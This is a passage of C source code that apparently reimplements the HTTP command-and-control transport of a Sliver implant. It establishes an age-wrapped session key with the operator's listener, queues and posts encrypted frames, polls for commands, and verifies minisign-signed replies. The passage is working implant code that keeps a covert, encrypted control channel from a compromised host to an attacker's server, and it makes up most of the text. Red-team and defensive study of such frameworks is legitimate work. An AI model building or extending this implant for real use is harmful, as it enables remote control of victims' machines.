  LOG_DEBUG("http-c2: session encoder %s", sliver_encoder_kind_name(s->enc));
  /* Create the flush mutex here, on the single-threaded init path: a lazily created
   * lock can be built twice by two threads that flush at the same moment, which
   * silently defeats the serialisation it exists for. */
  if (s->flush_lock == NULL) {
    s->flush_lock = sliver_mutex_create();
  }
  s->poll_timeout_ns = sliver_config_poll_timeout_ns();
  if (s->poll_timeout_ns <= 0) {
    /* Default so an idle poll does not spin: the listener answers 204 at once
     * when it has nothing queued, and without a non-zero timeout the session
     * loop would issue thousands of requests per minute. */
    s->poll_timeout_ns = 5000000000LL;
  }
  return 0;
}

int sliver_http_session_establish(sliver_http_session_t *s) {
  unsigned char key[SLIVER_CHACHAPOLY_KEY_LEN];
  sliver_buf_t init;
  unsigned char *wrapped = NULL;
  size_t wrapped_len = 0;
  unsigned char *encoded = NULL;
  size_t encoded_len = 0;
  unsigned char *resp = NULL;
  size_t resp_len = 0;
  int status = 0;
  int rc = -1;

  if (s == NULL) {
    return -1;
  }
  sliver_http_session_clear_error();
  if (sliver_random_bytes(key, sizeof(key)) != 0) {
    http_err("rng: cannot generate the session key");
    return -1;
  }
  /* HTTPSessionInit{ Key = 1 } */
  sliver_buf_init(&init);
  if (sliver_buf_put_bytes(&init, 1, key, sizeof(key)) != 0) {
    return -1;
  }

  if (sliver_age_keyex_to_server_config(init.data, init.len, &wrapped, &wrapped_len) != 0) {
    const char *sp = sliver_config_secret(SLIVER_SECRET_AGE_SERVER_PUBLIC_KEY);
    const char *pp = sliver_config_secret(SLIVER_SECRET_PEER_PUBLIC_KEY);
    const char *sk = sliver_config_secret(SLIVER_SECRET_PEER_PRIVATE_KEY);
    /* Nothing on the wire yet: this is the local wrap of our session key to the
     * listener's age recipient, so a failure means the injected material is wrong
     * (placeholder values, e.g. "age1server", are the classic case). */
    http_err("age: local wrap failed (server_pub=%u B, peer_pub=%u B, peer_priv=%u B)",
             sp != NULL ? (unsigned)strlen(sp) : 0u, pp != NULL ? (unsigned)strlen(pp) : 0u,
             sk != NULL ? (unsigned)strlen(sk) : 0u);
    LOG_WARN("http-c2: %s", sliver_http_session_last_error());
    goto done;
  }
  if (sliver_encoder_encode(s->enc, wrapped, wrapped_len, &encoded, &encoded_len) != 0) {
    http_err("encoder: cannot encode the init body with %s",
             sliver_encoder_kind_name(s->enc));
    LOG_WARN("http-c2: %s", sliver_http_session_last_error());
    goto done;
  }

  if (sliver_http_session_exchange(s, "POST", s->base_path, encoded, encoded_len, &status,
                                   &resp, &resp_len) != 0) {
    if (g_http_err[0] == '\0') {
      http_err("response: no reply to POST %s", s->base_path);
    }
    LOG_WARN("http-c2: %s", sliver_http_session_last_error());
    goto done;
  }
  if (status != 200) {
    http_err("http %d from POST %s (init rejected)", status, s->base_path);
    LOG_WARN("http-c2: %s", sliver_http_session_last_error());
    goto done;
  }
  if (!s->have_cookie) {
    http_err("response: init returned no session cookie (set-cookie missing)");
    LOG_WARN("http-c2: %s", sliver_http_session_last_error());
    goto done;
  }
  memcpy(s->key, key, sizeof(key));
  s->established = 1;
  rc = 0;

done:
  sliver_buf_free(&init);
  free(wrapped);
  free(encoded);
  free(resp);
  return rc;
}

int sliver_http_session_send(sliver_http_session_t *s, const void *envelope, size_t len) {
  unsigned char *cipher = NULL;
  size_t cipher_len = 0;
  unsigned char *encoded = NULL;
  size_t encoded_len = 0;
  unsigned char *request = NULL;
  size_t request_len = 0;
  long long now;
  int rc = 0;

  if (s == NULL || !s->established) {
    return -1;
  }
  if (sliver_cipher_encrypt(s->key, envelope, len, &cipher, &cipher_len) != 0) {
    return -1;
  }
  if (sliver_encoder_encode(s->enc, cipher, cipher_len, &encoded, &encoded_len) != 0) {
    free(cipher);
    return -1;
  }
  free(cipher);
  if (request_build(s, "POST", encoded, encoded_len, 1, &request, &request_len) != 0) {
    free(encoded);
    return -1;
  }
  free(encoded);

  /* Coalesce: a session profile batches frames that arrive together, a beacon
   * must not (its check-in has to hit the wire before the interval sleep). The
   * queue is capped so a stuck flush can never grow without bound. */
  /* Queue-full flush happens outside the lock: session_flush() takes it. */
  if (s->pending_len + request_len > HTTP_SESSION_MAX_PENDING) {
    (void)session_flush(s);
  }
  {
    sliver_mutex_t *qm = flush_mutex(s);
    if (qm != NULL) {
      sliver_mutex_lock(qm);
    }
    if (s->pending_len + request_len <= HTTP_SESSION_MAX_PENDING) {
      unsigned char *grown;
      if (s->pending_len + request_len > s->pending_cap) {
        size_t want = s->pending_cap == 0 ? 16384 : s->pending_cap;
        while (want < s->pending_len + request_len) {
          want *= 2;
        }
        grown = (unsigned char *)realloc(s->pending, want);
        if (grown == NULL) {
          if (qm != NULL) {
            sliver_mutex_unlock(qm);
          }
          free(request);
          return -1;
        }
        s->pending = grown;
        s->pending_cap = want;
      }
      memcpy(s->pending + s->pending_len, request, request_len);
      s->pending_len += request_len;
      if (s->pending_count == 0) {
        s->pending_since_ms = sliver_now_ms();
      }
      s->pending_count++;
    } else {
      if (qm != NULL) {
        sliver_mutex_unlock(qm);
      }
      free(request);
      LOG_WARN("http-c2: send queue full, dropping a frame");
      return -1;
    }
    if (qm != NULL) {
      sliver_mutex_unlock(qm);
    }
  }
  free(request);

  now = sliver_now_ms();
  (void)now;
  /* Always flush on the sending thread: it blocks only itself while reading the POST responses,
   * the poll loop keeps polling (deadlock fix, see the comment in sliver_http_session_recv).
   * One envelope per POST is also what the Go implant does. */
  rc = session_flush(s);
  if (rc > 0) {
    /* Frames were dropped by a transient failure; the session survives. */
    LOG_WARN("http-c2: batch dropped, session kept");
    rc = 0;
  }
  return rc;
}

int sliver_http_session_recv(sliver_http_session_t *s, sliver_buf_t *env_out) {
  unsigned char *resp = NULL;
  size_t resp_len = 0;
  int status = 0;
  int keep_alive = 1;
  int rc;

  if (env_out == NULL) {
    return -1;
  }
  sliver_buf_init(env_out);
  if (s == NULL || !s->established) {
    LOG_WARN("http-c2: recv on a session that is not established");
    return -1;
  }
  /* Do NOT flush the POST queue here.  The sender thread flushes and reads the POST responses
   * itself (see sliver_http_session_send).  Flushing from the poll loop made the poll thread block
   * on a POST response, which deadlocked with the server: the ACK frame's handler takes
   * tunnel.ToImplantMux while sendSocksDataToImplant holds it waiting for this very session to
   * poll (server/rpc/rpc-socks.go).  The cycle only ended on timeouts (5 s close / 15 s read)
   * -> 'implant connection closed' over http(s).  The poll thread must stay free to poll. */
  if (conn_open(s, 1, &s->poll_conn) != 0) {
    LOG_WARN("http-c2: poll connection open failed (%s)", sliver_http_session_last_error());
    return -1;
  }
  {
    unsigned char *request = NULL;
    size_t request_len = 0;
    if (request_build(s, "GET", NULL, 0, 1, &request, &request_len) != 0) {
      LOG_WARN("http-c2: poll request build failed");
      return -1;
    }
    rc = conn_write_all((session_conn_t *)s->poll_conn, request, request_len);
    free(request);
    if (rc != 0) {
      LOG_WARN("http-c2: poll request write failed (%s)", sliver_http_session_last_error());
      conn_release(&s->poll_conn);
      return -1;
    }
  }
  rc = conn_read_response(s, (session_conn_t *)s->poll_conn, &status, &resp, &resp_len,
                          &keep_alive);
  if (rc == 1) {
    /* Idle poll: nothing arrived within the poll window. The keep-alive connection is
     * still healthy, so keep it. Releasing it here forced a fresh TCP+TLS handshake
     * for every idle poll, which is the "read -> -2 each round" pattern in the field
     * logs and the reason poll_timeout_ns had no effect on HTTPS. */
    LOG_DEBUG("http-c2: poll idle (no response)");
    return 1;
  }
  if (rc < 0) {
    /* EOF or a hard error: this connection cannot be reused. */
    LOG_WARN("http-c2: poll response read failed (%s)", sliver_http_session_last_error());
    conn_release(&s->poll_conn);
    return -1;
  }
  if (!keep_alive) {
    conn_release(&s->poll_conn);
  }
  LOG_DEBUG("http-c2: poll status %d (%u bytes)", status, (unsigned)resp_len);
  if (status == 204 || status == 0) {
    free(resp);
    return 1; /* idle: nothing to do, keep the loop alive */
  }
  if (status == 403) {
    free(resp);
    LOG_WARN("http-c2: session expired (403)");
    s->established = 0;
    s->have_cookie = 0;
    conn_release(&s->post_conn);
    conn_release(&s->poll_conn);
    return -1;
  }
  if (status != 200 || resp_len == 0) {
    free(resp);
    return 1; /* an empty 200 is not an envelope; the link is fine */
  }
  {
    unsigned char *decoded = NULL;
    size_t decoded_len = 0;
    const char *pubkey;
    size_t min_signed = SLIVER_MINISIGN_RAW_SIG_LEN + SLIVER_CHACHAPOLY_NONCE_LEN +
                        SLIVER_CHACHAPOLY_TAG_LEN;
    if (sliver_encoder_decode(s->enc, resp, resp_len, &decoded, &decoded_len) != 0) {
      http_err("encoder: poll body failed to decode with %s (%u bytes)",
               sliver_encoder_kind_name(s->enc), (unsigned)resp_len);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      free(resp);
      return 1; /* unusable body: drop it, the link is still alive */
    }
    free(resp);
    /* Downstream bodies are [74B minisign raw signature][nonce12||AEAD], because
     * the server's CipherContext.Encrypt signs what it just encrypted
     * (server/cryptography: Encrypt -> append(rawSig, ciphertext)). The Go
     * implant refuses a body shorter than the signature or one whose signature
     * does not verify (implant CipherContext.Decrypt), so mirror that instead of
     * skipping the header: an unverified body is exactly what a MITM would send.
     *
     * Upstream is the opposite: the server's Decrypt takes the nonce from byte 0
     * and does NOT strip a signature, so send() must keep posting the bare
     * nonce||AEAD. */
    if (decoded_len < min_signed) {
      http_err("signature: poll body too short for a signed envelope (%u bytes)",
               (unsigned)decoded_len);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      free(decoded);
      return 1; /* dropped, link alive */
    }
    pubkey = sliver_config_secret(SLIVER_SECRET_MINISIGN_SERVER_PUBLIC_KEY);
    if (pubkey == NULL || pubkey[0] == '\0') {
      http_err("signature: no minisign server public key injected");
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      free(decoded);
      return 1;
    }
    if (sliver_minisign_raw_verify(pubkey, decoded, decoded + SLIVER_MINISIGN_RAW_SIG_LEN,
                                   decoded_len - SLIVER_MINISIGN_RAW_SIG_LEN) != 0) {
      http_err("signature: poll body signature invalid (%u bytes)", (unsigned)decoded_len);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
      free(decoded);
      return 1; /* dropped, link alive */
    }
    rc = sliver_cipher_decrypt(s->key, decoded + SLIVER_MINISIGN_RAW_SIG_LEN,
                               decoded_len - SLIVER_MINISIGN_RAW_SIG_LEN, &env_out->data,
                               &env_out->len);
    if (rc != 0) {
      http_err("cipher: poll body failed to decrypt (%u bytes, signature ok)",
               (unsigned)decoded_len);
      LOG_WARN("http-c2: %s", sliver_http_session_last_error());
    }
    free(decoded);
    return rc == 0 ? 0 : 1;
  }
}

void sliver_http_session_close(sliver_http_session_t *s) {
  if (s == NULL) {
    return;
  }
  /* Best effort, but bounded: session_flush() drains up to 8 responses with the normal
   * per-response timeout (15 s each), so a teardown on the reconnect path used to stall
   * for minutes. Give the existing connection a 1 s budget; a failure just drops the
   * batch, which the reconnect would have done anyway. */
  if (s->post_conn != NULL) {
    ((session_conn_t *)s->post_conn)->timeout_ms = 1000;
  }
  (void)session_flush(s);
  conn_release(&s->post_conn);
  conn_release(&s->poll_conn);
  free(s->pending);
  s->pending = NULL;
  /* Reconnects re-init the struct with memset, which would drop this mutex and leak
   * one handle per reconnect - over hours of flapping that is a slow fd leak. */
  if (s->flush_lock != NULL) {
    sliver_mutex_destroy((sliver_mutex_t *)s->flush_lock);
    s->flush_lock = NULL;
  }
  s->pending_cap = 0;
  s->established = 0;
  s->have_cookie = 0;
  s->cookie_name[0] = '\0';
  s->cookie_value[0] = '\0';
  sliver_secure_zero(s->key, sizeof(s->key));
}
